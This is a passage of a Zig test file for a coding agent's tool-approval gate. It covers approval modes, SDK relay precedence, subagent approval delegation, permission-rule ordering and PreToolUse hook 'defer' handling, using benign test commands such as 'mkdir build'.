    ctx.plan_approved = false;
    try testing.expectEqualStrings("plan", gateApprovalMode(ctx));
}

test "no permission_mode_override falls back to cfg.approval_mode byte-for-byte" {
    // No-regression: when the override is absent the gate must pass the config
    // string unchanged so legacy tiered-auto/manual/strict behavior is intact.
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);
    testing.allocator.free(cfg.approval_mode);
    cfg.approval_mode = try testing.allocator.dupe(u8, "tiered-auto");

    var session_tools = std.StringHashMap(void).init(testing.allocator);
    defer session_tools.deinit();

    const ctx = ToolExecContext{
        .allocator = testing.allocator,
        .cwd = "/repo",
        .cfg = &cfg,
        .policy = undefined,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = undefined,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        // permission_mode_override left at its null default.
    };

    try testing.expectEqualStrings("tiered-auto", effectiveApprovalMode(ctx));
    try testing.expect(ctx.cfg.approval_mode.ptr == effectiveApprovalMode(ctx).ptr);
}

test "effectiveApproval prefers the SDK relay when host-driven, else falls back" {
    // sdk-headless-05: when `sdk_relay` is set the gate routes permission to the
    // relay (even non-interactive); without it the existing precedence holds
    // (non-interactive -> none; interactive -> REPL handler or stdin).
    var session_tools = std.StringHashMap(void).init(testing.allocator);
    defer session_tools.deinit();

    // A trivial relay marker + prompt; we only assert pointer identity here.
    const Relay = struct {
        var sentinel: u8 = 0;
        fn prompt(c: *anyopaque, message: []const u8) anyerror!types.ApprovalResponse {
            _ = c;
            _ = message;
            return .approve;
        }
    };
    const relay_handler = ApprovalHandler{ .ctx = @ptrCast(&Relay.sentinel), .prompt = Relay.prompt };

    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    // Base context: non-interactive, no relay -> no approver (auto-deny path).
    var base = ToolExecContext{
        .allocator = testing.allocator,
        .cwd = "/repo",
        .cfg = &cfg,
        .policy = undefined,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = undefined,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
    };

    var tok: u8 = 0;

    // 1. Non-interactive, no relay: no approver, and not "interactive" for the gate.
    {
        const a = effectiveApproval(base, &tok);
        try testing.expect(a.prompt == null);
        try testing.expect(!effectiveInteractive(base));
    }

    // 2. Host-driven (relay set), still non-interactive: relay wins and the gate
    //    treats the session as interactive.
    base.sdk_relay = relay_handler;
    {
        const a = effectiveApproval(base, &tok);
        try testing.expect(a.prompt == Relay.prompt);
        try testing.expectEqual(@as(*anyopaque, @ptrCast(&Relay.sentinel)), a.ctx.?);
        try testing.expect(effectiveInteractive(base));
    }

    // 3. No relay, interactive, no REPL handler: stdin fallback.
    base.sdk_relay = null;
    base.interactive = true;
    {
        const a = effectiveApproval(base, &tok);
        try testing.expect(a.prompt == stdinApprovalPromptWithCtx);
    }

    // 4. cli-flags-missed-114/116/headless-sdk-13: --permission-prompts none
    // wins over EVERYTHING, including a live SDK relay and interactive mode
    // -- nobody answers, so no can_use_tool relay, no REPL handler, no stdin
    // prompt, and the gate is no longer "interactive" for ask-tier purposes.
    base.sdk_relay = relay_handler;
    testing.allocator.free(cfg.permission_prompts);
    cfg.permission_prompts = try testing.allocator.dupe(u8, "none");
    {
        const a = effectiveApproval(base, &tok);
        try testing.expect(a.prompt == null);
        try testing.expect(a.ctx == null);
        try testing.expect(!effectiveInteractive(base));
        try testing.expect(rewritingApprover(base) == null);
    }

    // 5. bench-r7: `permissions.denyInsteadOfPrompting` does the same for a
    // session of any kind, with the flag back at its permissive default --
    // "Claude Code doesn't ask your `canUseTool` callback or
    // `--permission-prompt-tool`", both of which arrive here as `sdk_relay`.
    // An interactive session loses its stdin prompt too, because the key is
    // documented to apply to "interactive terminal sessions" as well.
    testing.allocator.free(cfg.permission_prompts);
    cfg.permission_prompts = try testing.allocator.dupe(u8, "host");
    cfg.deny_instead_of_prompting = true;
    {
        const a = effectiveApproval(base, &tok);
        try testing.expect(a.prompt == null);
        try testing.expect(a.ctx == null);
        try testing.expect(!effectiveInteractive(base));
        try testing.expect(rewritingApprover(base) == null);
    }

    // 6. ...and turning the key off restores the relay, proving step 5 was
    // the key's work and not a leftover from step 4.
    cfg.deny_instead_of_prompting = false;
    {
        const a = effectiveApproval(base, &tok);
        try testing.expect(a.prompt == Relay.prompt);
        try testing.expect(effectiveInteractive(base));
    }
}

test "bench-r14: a child runtime's Write reaches the parent's approver under the built-in default" {
    // Every non-interactive CHILD runtime zcode spawns for itself -- a Task
    // subagent, a forked skill -- is built with `interactive = false` and no
    // approver of its own. Under the built-in `default` mode that made
    // `approval.evaluate` take the `!interactive or prompt_cb == null` arm and
    // return "permission mode requires interactive approval" for every
    // MEDIUM-tier call, so a subagent of an ordinary flagless session could
    // `Delete` (tier HIGH, rescued by `auto_approve_high`) but could no longer
    // `Write`, `Edit`, or run a non-read-only `Bash`. There was no prompt and
    // nothing for the user to answer.
    //
    // `approval_delegate` is the parent's live approver: the parent is parked
    // inside this child's turn loop, on the same thread, so its handler can
    // answer. Nothing is auto-approved -- the human is asked, exactly as they
    // would be for the same Write in the parent turn.
    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");
    const test_helpers = @import("core/test_helpers.zig");
    const alloc = testing.allocator;

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(cwd);

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    // The BUILT-IN default, stated rather than inherited so this test is
    // about the posture a flagless install actually gets.
    try testing.expectEqualStrings("default", cfg.approval_mode);
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    // Joined rather than realpath'd: the file does not exist yet -- the child
    // creating it is the whole point.
    const target = try std.fs.path.join(alloc, &.{ cwd, "child-wrote-this.txt" });
    defer alloc.free(target);
    const args = try std.fmt.allocPrint(alloc, "file_path={s}\ncontent=hello", .{target});
    defer alloc.free(args);

    var approver = RecordingApprover{};
    var child = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        // The exact shape of every child spawn site in `agent_runtime`.
        .interactive = false,
        .auto_approve_high = true,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
    };

    // Before: the regression. Tier MEDIUM, nobody to ask, hard denial.
    {
        try testing.expect(!effectiveInteractive(child));
        var trace = try executeToolCall(child, "Write", args);
        defer trace.deinit(alloc);
        try testing.expect(!trace.executed);
        try testing.expectEqual(types.ApprovalState.denied, trace.approval_state);
        try testing.expectEqual(@as(usize, 0), approver.asked);
    }

    // After: the parent's approver answers, and the write lands.
    child.approval_delegate = approver.handler();
    try testing.expect(effectiveInteractive(child));
    {
        var trace = try executeToolCall(child, "Write", args);
        defer trace.deinit(alloc);
        try testing.expect(trace.executed);
        try testing.expectEqual(@as(usize, 1), approver.asked);
        const written = try tmp.dir.readFileAlloc(@import("zcode_runtime").io, "child-wrote-this.txt", alloc, .limited(64));
        defer alloc.free(written);
        try testing.expect(std.mem.indexOf(u8, written, "hello") != null);
    }

    // The rewrite seam has to agree with the prompt seam: the delegate is the
    // authorizer that actually answered, so it is the one whose `updatedInput`
    // may be read back. Disagreeing silently drops a rewrite and runs the
    // model's original arguments, which is not what was approved.
    try testing.expect(rewritingApprover(child).?.prompt == RecordingApprover.prompt);

    // And the delegate can only ever ADD an approver: a session with no
    // approval surface still auto-denies, interactive or not.
    alloc.free(cfg.permission_prompts);
    cfg.permission_prompts = try alloc.dupe(u8, "none");
    try testing.expect(!effectiveInteractive(child));
    var tok: u8 = 0;
    try testing.expect(effectiveApproval(child, &tok).prompt == null);
    try testing.expect(rewritingApprover(child) == null);
}

test "acceptEdits bash auto-allow gate: filesystem command allows, non-filesystem passes through" {
    // bash-shell-09: the gate's acceptEdits bash auto-allow decision. Under
    // effective mode acceptEdits, a fully-filesystem command (mkdir build) is
    // auto-allowed by the mode -- the gate returns it directly as .auto_approved
    // without prompting. A non-filesystem command (python x.py) is NOT auto-
    // allowed; it falls through to the generic gate (which, non-interactive at
    // MEDIUM, denies). We test the gate's decision helper directly so there is no
    // filesystem side effect from actually dispatching the command.
    //
    // zcode serializes tool args to key=value / "key":"value" text before the
    // gate (parse_helpers.parseToolArgs), not raw JSON with outer braces, so the
    // args here use that on-the-wire shape. getArg parses both forms.
    const fs_args = "command=mkdir build";
    const fs_args_json = "\"command\":\"mkdir build\"";
    const py_args = "command=python x.py";

    // Canonical bash tool + acceptEdits + filesystem command -> auto-allow.
    try testing.expect(acceptEditsBashAutoAllows("Bash", "acceptEdits", fs_args));
    try testing.expect(acceptEditsBashAutoAllows("Bash", "acceptEdits", fs_args_json));
    // Tool-name aliases are covered (effective_name may be the raw name).
    try testing.expect(acceptEditsBashAutoAllows("bash", "acceptEdits", fs_args));
    try testing.expect(acceptEditsBashAutoAllows("shell", "acceptEdits", fs_args));

    // Non-filesystem command -> passthrough (the gate does not short-circuit).
    try testing.expect(!acceptEditsBashAutoAllows("Bash", "acceptEdits", py_args));

    // Only acceptEdits triggers the auto-allow; default/plan/tiered-auto do not.
    try testing.expect(!acceptEditsBashAutoAllows("Bash", "default", fs_args));
    try testing.expect(!acceptEditsBashAutoAllows("Bash", "plan", fs_args));
    try testing.expect(!acceptEditsBashAutoAllows("Bash", "tiered-auto", fs_args));

    // Non-bash tools never use this path even under acceptEdits.
    try testing.expect(!acceptEditsBashAutoAllows("Write", "acceptEdits", fs_args));

    // A missing command field -> passthrough (no auto-allow).
    try testing.expect(!acceptEditsBashAutoAllows("Bash", "acceptEdits", "path=foo"));
}

test "acceptEdits bash auto-allow gate: deny rule precedes the mode auto-allow" {
    // bash-shell-09 ordering: an explicit `deny Bash(mkdir*)` rule must still
    // deny `mkdir build` even in acceptEdits mode. The gate runs the rule block
    // (which returns .deny and short-circuits) BEFORE the acceptEdits bash check,
    // so deny precedence holds structurally. We prove it two ways: (1) the rule
    // store's decide() returns .deny for the command, and (2) absent the rule the
    // mode helper WOULD have auto-allowed it -- so the deny rule is what wins.
    const permission_rules = @import("core/permission_rules.zig");
    var store = permission_rules.Store.init(testing.allocator);
    defer store.deinit();

    try store.addRule(.deny, .global, "Bash", "mkdir*", "rules.tsv", 1, "test");

    const fs_args = "command=mkdir build";

    // The rule block (which runs first in executeToolCall) returns deny. The
    // store's args matcher floats `mkdir*` against the serialized args text.
    const decided = store.decide("/repo", "Bash", fs_args).?;
    try testing.expectEqual(permission_rules.Action.deny, decided.action);

    // Absent the rule, acceptEdits would auto-allow -- confirming the deny rule,
    // evaluated earlier in the gate, is what overrides it.
    try testing.expect(acceptEditsBashAutoAllows("Bash", "acceptEdits", fs_args));
}

// --- hooks-20 (Task 9): PreToolUse permissionDecision allow/ask + updatedInput ---

test "preToolHookAction maps permissionDecision and blocked to an approval action" {
    // Pure decision mapping (no IO): the load-bearing translation from a hook
    // result into the approval branch executeToolCall takes.
    const mk = struct {
        fn r(blocked: bool, perm: hooks_mod.HookPermission) hooks_mod.HookRunResult {
            return .{ .ran = true, .blocked = blocked, .output = "", .permission = perm };
        }
    };

    // permissionDecision drives allow / ask / deny.
    try testing.expectEqual(PreToolHookAction.allow, preToolHookAction(mk.r(false, .allow)));
    try testing.expectEqual(PreToolHookAction.ask, preToolHookAction(mk.r(false, .ask)));
    try testing.expectEqual(PreToolHookAction.deny, preToolHookAction(mk.r(false, .deny)));
    // No decision -> the normal approval flow decides.
    try testing.expectEqual(PreToolHookAction.none, preToolHookAction(mk.r(false, .none)));
    // A blocking hook (exit 2 / decision:block) denies regardless of permission.
    try testing.expectEqual(PreToolHookAction.deny, preToolHookAction(mk.r(true, .none)));
    // deny wins over a stray allow so a blocking hook is never auto-approved.
    try testing.expectEqual(PreToolHookAction.deny, preToolHookAction(mk.r(true, .allow)));

    // bench-r21: the fourth decision gets its own action, so the switch in
    // `executeToolCall` can answer it ABOVE the permission engine.
    try testing.expectEqual(PreToolHookAction.deferred, preToolHookAction(mk.r(false, .deferred)));
    // `deny > defer`, the first half of the documented precedence: a blocking
    // hook is not turned into a resumable pending call.
    try testing.expectEqual(PreToolHookAction.deny, preToolHookAction(mk.r(true, .deferred)));
}

test "bench-r21: a defer decision is honoured only in the documented shape" {
    // Claude Code "honors `defer` only in non-interactive mode with the `-p`
    // flag, and only when Claude makes a single tool call in the turn", and
    // `deferred_tool_use` has to carry "the tool's id". Outside that shape the
    // decision becomes `.ask`, never `.none`: `.none` is the one reading that
    // hands the call to the approval flow, where an allow rule would run it.
    const alloc = testing.allocator;
    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd = try @import("core/test_helpers.zig").tmpDirCwd(alloc, &tmp);
    defer alloc.free(cwd);

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();
    var rules = permission_rules_mod.Store.init(alloc);
    defer rules.deinit();

    const base = testExecContext(alloc, cwd, &cfg, &policy, &audit, &session_tools, &rules);
    const mk = struct {
        fn ctx(
            template: ToolExecContext,
            interactive: bool,
            delegate: ?ApprovalHandler,
            round_tool_calls: usize,
            wire_call_id: []const u8,
            is_root_turn: bool,
        ) ToolExecContext {
            var c = template;
            c.interactive = interactive;
            c.approval_delegate = delegate;
            c.round_tool_calls = round_tool_calls;
            c.wire_call_id = wire_call_id;
            c.is_root_turn = is_root_turn;
            return c;
        }
    };
    const delegate: ApprovalHandler = .{ .ctx = undefined, .prompt = stdinApprovalPromptWithCtx };

    // A `-p` run answering the model's own single call on the root turn:
    // honoured.
    const honoured = mk.ctx(base, false, null, 1, "toolu_1", true);
    try testing.expect(deferDecisionHonoured(honoured));
    try testing.expectEqual(PreToolHookAction.deferred, resolvePreToolHookAction(honoured, .deferred));

    // An interactive terminal session: there is no host to hand it back to.
    try testing.expect(!deferDecisionHonoured(mk.ctx(base, true, null, 1, "toolu_1", true)));
    // A child run whose prompts are answered by the human at the parent.
    try testing.expect(!deferDecisionHonoured(mk.ctx(base, false, delegate, 1, "toolu_1", true)));
    // "Several tool calls at once": a deferral is a whole-turn outcome, and a
    // round that asked for three calls has no single pending call to name.
    try testing.expect(!deferDecisionHonoured(mk.ctx(base, false, null, 3, "toolu_1", true)));
    // No model round behind the call at all -- not the documented shape, and
    // never guessed to be 1.
    try testing.expect(!deferDecisionHonoured(mk.ctx(base, false, null, 0, "toolu_1", true)));
    // A call zcode synthesized for itself (the bare-shell direct dispatch):
    // no `tool_use` id exists yet, so nothing could resume it -- and since
    // that dispatch runs BEFORE the first model request, honouring it would
    // end the turn in place of the model's real call.
    try testing.expect(!deferDecisionHonoured(mk.ctx(base, false, null, 1, "", true)));
    // A CHILD runtime in an unattended run -- an Agent/Task subagent, a forked
    // skill, a background agent. It has the root turn's exact shape (in a `-p`
    // run `delegableApprover` returns null, so `interactive == false` and
    // `approval_delegate == null` both hold), and honouring the decision there
    // ends only the child's turn: the parent frees the child's traces without
    // merging them, so no `deferred_tool_use` is ever emitted and the call is
    // silently skipped. This is the condition the other three cannot express.
    try testing.expect(!deferDecisionHonoured(mk.ctx(base, false, null, 1, "toolu_1", false)));

    // Every unhonourable shape resolves to `.ask`, which an unattended run
    // refuses and an interactive one puts to the human -- never to `.none`,
    // which would let a matching allow rule authorise the call.
    try testing.expectEqual(
        PreToolHookAction.ask,
        resolvePreToolHookAction(mk.ctx(base, true, null, 1, "toolu_1", true), .deferred),
    );
    try testing.expectEqual(
        PreToolHookAction.ask,
        resolvePreToolHookAction(mk.ctx(base, false, null, 3, "toolu_1", true), .deferred),
    );
    try testing.expectEqual(
        PreToolHookAction.ask,
        resolvePreToolHookAction(mk.ctx(base, false, null, 1, "toolu_1", false), .deferred),
    );
    // The resolver touches nothing else: the other three actions pass through
    // whatever the session shape is.
    for ([_]PreToolHookAction{ .none, .allow, .ask, .deny }) |action| {
        try testing.expectEqual(action, resolvePreToolHookAction(honoured, action));
    }
}

/// The hook body every `defer` gate case installs: the fourth documented
/// `permissionDecision`, with a reason that must stay out of the notice.
const DEFER_HOOK_STDOUT =
    "{\"hookSpecificOutput\":{\"hookEventName\":\"PreToolUse\",\"permissionDecision\":\"defer\",\"permissionDecisionReason\":\"the host application decides this one\"}}";

/// The `PermissionRequestCase` shape a `defer` is documented for: an
/// unattended run, on the root turn, answering one model-minted call.
fn deferCase(tool_args: []const u8) PermissionRequestCase {
    return .{
        .hook_stdout = DEFER_HOOK_STDOUT,
        .hook_event = "PreToolUse",
        .tool_args = tool_args,
        .interactive = false,
        .round_tool_calls = 1,
        .wire_call_id = "toolu_defer_test",
        .is_root_turn = true,
    };
}

test "bench-r21: a deny rule does not turn an honoured defer into a denial" {
    // The place the published prose and the observed behaviour pull apart, and
    // the reason the `.deferred` arm returns ABOVE the rule engine and stays
    // there. "PreToolUse hook decisions don't bypass permission rules. Claude
    // Code evaluates deny and ask rules regardless of what a PreToolUse hook
    // returns: a matching deny rule blocks the call" reads like a deferral
    // should come back as a denial. Black-box against the reference it does
    // not: `deny: ["Bash(mkdir:*)"]` plus a `defer` hook ends the turn after
    // ONE request with `stop_reason: "tool_deferred"`, `subtype: "success"`,
    // `permission_denials: []` and a `deferred_tool_use` naming the denied
    // command -- byte-for-byte the envelope it produces with no rule at all --
    // while the directory is still never created. The same rule with no hook
    // denies the call and takes a second turn, so the rule is live.
    //
    // So the rule keeps the only guarantee it makes here: nothing executes.
    // What it does not do is re-describe a pending call as a refused one.
    // Pinned end-to-end by
    // `bench/scenarios/hooks/pretooluse-defer-decision-outranks-a-deny-rule`;
    // this is the gate-level half, so a change here fails without a bench run.
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const env_root = try @import("core/test_helpers.zig").tmpDirCwd(alloc, &tmp);
    defer alloc.free(env_root);
    var env_ov = try PreToolHookTestEnv.install(alloc, env_root);
    defer env_ov.deinit();

    var rules = permission_rules_mod.Store.init(alloc);
    defer rules.deinit();
    try rules.addSettingsFileRuleString(.deny, .global, "Bash(mkdir:*)", "/w/.zcode/settings.json", "user settings");

    var case = deferCase("command=mkdir deferred-and-denied");
    case.rules = &rules;

    var cwd: []u8 = &.{};
    var trace = try runPermissionRequestCase(alloc, &tmp, case, &cwd);
    defer alloc.free(cwd);
    defer trace.deinit(alloc);

    try testing.expect(trace.deferred);
    // The load-bearing half of the deny rule, which the deferral does not
    // weaken: the command does not run.
    try testing.expect(!trace.executed);
    try expectFileInCwd(alloc, cwd, "deferred-and-denied", false);
}

test "bench-r21: the permission mode does not turn an honoured defer into a denial" {
    // The same observation for the mode rather than the rule store, and the
    // reason `modeVetoesCall`'s "every authorizing path is below me" list
    // exempts the `.deferred` arm instead of being called from it. Plan mode's
    // edit block is the strongest form of the question -- it is the one verdict
    // "an allow rule cannot lift", kept "wherever Claude Code runs without an
    // interactive terminal, including non-interactive runs with `-p`" -- and a
    // `defer` on a `Write` under `--permission-mode plan` still comes back from
    // the reference as `stop_reason: "tool_deferred"` with the file unwritten.
    // The arm authorizes nothing, so the veto has nothing to veto.
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const env_root = try @import("core/test_helpers.zig").tmpDirCwd(alloc, &tmp);
    defer alloc.free(env_root);
    var env_ov = try PreToolHookTestEnv.install(alloc, env_root);
    defer env_ov.deinit();

    var case = deferCase("path=plan-deferred.txt\ncontent=x");
    case.tool_name = "Write";
    case.approval_mode = "plan";

    var cwd: []u8 = &.{};
    var trace = try runPermissionRequestCase(alloc, &tmp, case, &cwd);
    defer alloc.free(cwd);
    defer trace.deinit(alloc);

    try testing.expect(trace.deferred);
    try testing.expect(!trace.executed);
    try expectFileInCwd(alloc, cwd, "plan-deferred.txt", false);
}

test "bench-r21: a defer a child runtime cannot honour is refused, not silently skipped" {
    // `deferDecisionHonoured` without a root-turn condition honoured a `defer`
    // in a CHILD runtime -- an Agent/Task subagent, a forked skill, a
    // background agent -- whose outcome is then thrown away: ending the
    // child's turn tells no host anything, the parent frees the child's traces
    // without merging them, `stop_reason` stays `end_turn`, and the call is
    // silently skipped. Out of the documented scope, so it falls through
    // `resolvePreToolHookAction` to `.ask`, and an unattended run with nobody
    // to ask refuses it.
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const env_root = try @import("core/test_helpers.zig").tmpDirCwd(alloc, &tmp);
    defer alloc.free(env_root);
    var env_ov = try PreToolHookTestEnv.install(alloc, env_root);
    defer env_ov.deinit();

    var case = deferCase("command=mkdir child-deferred");
    case.is_root_turn = false; // a child runtime's turn

    var cwd: []u8 = &.{};
    var trace = try runPermissionRequestCase(alloc, &tmp, case, &cwd);
    defer alloc.free(cwd);
    defer trace.deinit(alloc);

    try testing.expect(!trace.deferred);
    try testing.expect(!trace.executed);
    try expectFileInCwd(alloc, cwd, "child-deferred", false);
}

test "bench-r21: the root turn's defer is still honoured, with no rule in the picture" {
    // The counterweight to the three above: the shape the decision IS
    // documented for still ends the turn with a resumable pending call, so the
    // new conditions cannot have been bought by switching `defer` off.
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const env_root = try @import("core/test_helpers.zig").tmpDirCwd(alloc, &tmp);
    defer alloc.free(env_root);
    var env_ov = try PreToolHookTestEnv.install(alloc, env_root);
    defer env_ov.deinit();

    var cwd: []u8 = &.{};
    var trace = try runPermissionRequestCase(alloc, &tmp, deferCase("command=mkdir root-deferred"), &cwd);
    defer alloc.free(cwd);
    defer trace.deinit(alloc);

    try testing.expect(trace.deferred);
    try testing.expect(!trace.executed);
    try testing.expectEqualStrings(DEFERRED_TOOL_OUTPUT, trace.output);
    // "For `allow` and `defer`, written to the debug log only": the hook's own
    // words stay out of the model- and user-facing notice.
    try testing.expect(std.mem.indexOf(u8, trace.output, "the host application decides") == null);
    try expectFileInCwd(alloc, cwd, "root-deferred", false);
}

test "bench-r21: an allow rule still loses to a defer the session honours" {
    // The precedence the early return exists for, kept by the deny-only
    // re-check: `deny > defer > ask > allow`, so `permissions.allow:
    // ["Bash(mkdir:*)"]` -- which authorises this exact command on its own --
    // must not run it and then report it as pending.
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const env_root = try @import("core/test_helpers.zig").tmpDirCwd(alloc, &tmp);
    defer alloc.free(env_root);
    var env_ov = try PreToolHookTestEnv.install(alloc, env_root);
    defer env_ov.deinit();

    var rules = permission_rules_mod.Store.init(alloc);
    defer rules.deinit();
    try rules.addSettingsFileRuleString(.allow, .global, "Bash(mkdir:*)", "/w/.zcode/settings.json", "user settings");

    var case = deferCase("command=mkdir allowed-but-deferred");
    case.rules = &rules;

    var cwd: []u8 = &.{};
    var trace = try runPermissionRequestCase(alloc, &tmp, case, &cwd);
    defer alloc.free(cwd);
    defer trace.deinit(alloc);

    try testing.expect(trace.deferred);
    try testing.expect(!trace.executed);
    try expectFileInCwd(alloc, cwd, "allowed-but-deferred", false);
}

/// Test helper: write `body` into `dir` at `sub_path` with the executable bit
/// set, so a settings hook can name it as a `command` directly. Keeping a hook
/// fixture in a real script file is what lets a test carry JSON in the hook's
/// stdout without nesting JSON inside shell inside JSON.
fn writeExecutableTestScript(dir: std.Io.Dir, sub_path: []const u8, body: []const u8) !void {
    const rt = @import("zcode_runtime");
    const f = try dir.createFile(rt.io, sub_path, .{
        .truncate = true,
        .permissions = std.Io.File.Permissions.fromMode(0o755),
    });
    defer f.close(rt.io);
    try f.writeStreamingAll(rt.io, body);
}

const PreToolHookTestEnv = struct {
    prev_home: ?[]u8,
    prev_xdg: ?[]u8,
    allocator: std.mem.Allocator,

    extern "c" fn setenv(name: [*:0]const u8, value: [*:0]const u8, overwrite: c_int) c_int;
    extern "c" fn unsetenv(name: [*:0]const u8) c_int;

    fn install(allocator: std.mem.Allocator, home: []const u8) !PreToolHookTestEnv {
        const paths_mod = @import("core/paths.zig");
        const prev_home = if (env_mod.getOwned(allocator, "HOME")) |v| v else |_| null;
        const prev_xdg = if (env_mod.getOwned(allocator, "XDG_CONFIG_HOME")) |v| v else |_| null;

        const home_z = try allocator.dupeSentinel(u8, home, 0);
        defer allocator.free(home_z);
        _ = setenv("HOME", home_z, 1);
        _ = unsetenv("XDG_CONFIG_HOME");

        const zcode_home = try std.fs.path.join(allocator, &.{ home, ".zcode" });
        defer allocator.free(zcode_home);
        try paths_mod.ensureDir(zcode_home);
        return .{ .prev_home = prev_home, .prev_xdg = prev_xdg, .allocator = allocator };
    }

    fn deinit(self: *PreToolHookTestEnv) void {
        if (self.prev_home) |h| {
            const z = self.allocator.dupeSentinel(u8, h, 0) catch return;
            defer self.allocator.free(z);
            _ = setenv("HOME", z, 1);
            self.allocator.free(h);
        } else _ = unsetenv("HOME");
        if (self.prev_xdg) |x| {
            const z = self.allocator.dupeSentinel(u8, x, 0) catch return;
            defer self.allocator.free(z);
            _ = setenv("XDG_CONFIG_HOME", z, 1);
            self.allocator.free(x);
        } else _ = unsetenv("XDG_CONFIG_HOME");
    }
};

/// Recording approval handler: counts how many times the front-end was asked to
/// approve a tool, and always answers `approve`. Lets the tests assert WHETHER a
/// prompt happened (the observable difference between hook allow / ask / none).
const RecordingApprover = struct {
    asked: usize = 0,

    fn prompt(ctx: *anyopaque, message: []const u8) anyerror!types.ApprovalResponse {
        _ = message;
        const self: *RecordingApprover = @ptrCast(@alignCast(ctx));
        self.asked += 1;
        return .approve;
    }

    fn handler(self: *RecordingApprover) ApprovalHandler {
        return .{ .ctx = @ptrCast(self), .prompt = RecordingApprover.prompt };
    }
};

/// Stand up a hermetic ToolExecContext + a user-scope settings.json PreToolUse
/// hook, run `executeToolCall` against a Read of a temp file, and return the
/// resulting trace plus how many times the approver was asked. Single helper so
/// the four decision branches (allow / ask / deny / updatedInput) share setup.
fn runPreToolHookCase(
    allocator: std.mem.Allocator,
    tmp: *std.testing.TmpDir,
    approval_mode: []const u8,
    hook_command: []const u8,
    tool_name: []const u8,
    tool_args: []const u8,
    approver: *RecordingApprover,
) !ToolTrace {
    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");
    const test_helpers = @import("core/test_helpers.zig");

    const cwd = try test_helpers.tmpDirCwd(allocator, tmp);
    defer allocator.free(cwd);

    // User-scope settings.json (HOME/.zcode) needs no trust gate.
    const settings = try std.fmt.allocPrint(
        allocator,
        "{{\"hooks\":{{\"PreToolUse\":[{{\"matcher\":\"*\",\"hooks\":[{{\"type\":\"command\",\"command\":\"{s}\"}}]}}]}}}}",
        .{hook_command},
    );
    defer allocator.free(settings);
    const rt = @import("zcode_runtime");
    tmp.dir.createDirPath(rt.io, ".zcode") catch {};
    try tmp.dir.writeFile(rt.io, .{ .sub_path = ".zcode/settings.json", .data = settings });

    var cfg = try config_mod.Config.init(allocator);
    defer cfg.deinit(allocator);
    allocator.free(cfg.approval_mode);
    cfg.approval_mode = try allocator.dupe(u8, approval_mode);
    cfg.mcp_tool_bridge_enabled = false; // ctx.mcp stays undefined and unused
    allocator.free(cfg.sandbox);
    cfg.sandbox = try allocator.dupe(u8, "danger-full-access"); // no sandbox blocking in tests

    var policy = try policy_mod.Policy.init(allocator);
    defer policy.deinit();

    var audit = try logger_mod.AuditLogger.init(allocator, cwd);
    defer audit.deinit();

    var session_tools = std.StringHashMap(void).init(allocator);
    defer session_tools.deinit();

    const ctx = ToolExecContext{
        .allocator = allocator,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = true,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = approver.handler(),
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
    };

    return executeToolCall(ctx, tool_name, tool_args);
}

test "hooks-20: PreToolUse allow auto-approves without asking the user" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
